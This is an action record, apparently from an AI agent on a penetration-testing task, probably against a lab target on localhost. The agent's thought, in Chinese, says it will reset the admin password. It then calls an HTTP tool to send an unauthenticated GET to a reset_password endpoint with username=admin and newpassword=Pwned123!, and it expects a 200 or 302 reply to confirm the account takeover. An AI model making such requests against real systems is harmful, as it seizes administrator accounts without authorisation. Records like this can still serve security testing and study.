# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 重置admin密码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 期望200/302确认密码重置成功","directly_call_identifier":"reset_admin_password","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"username=admin\u0026newpassword=Pwned123!","redirect-times":"0","show-request":"yes","timeout":"10","url":"http://127.0.0.1:32794/reset_password"},"human_readable_thought":"重置admin密码"}
```

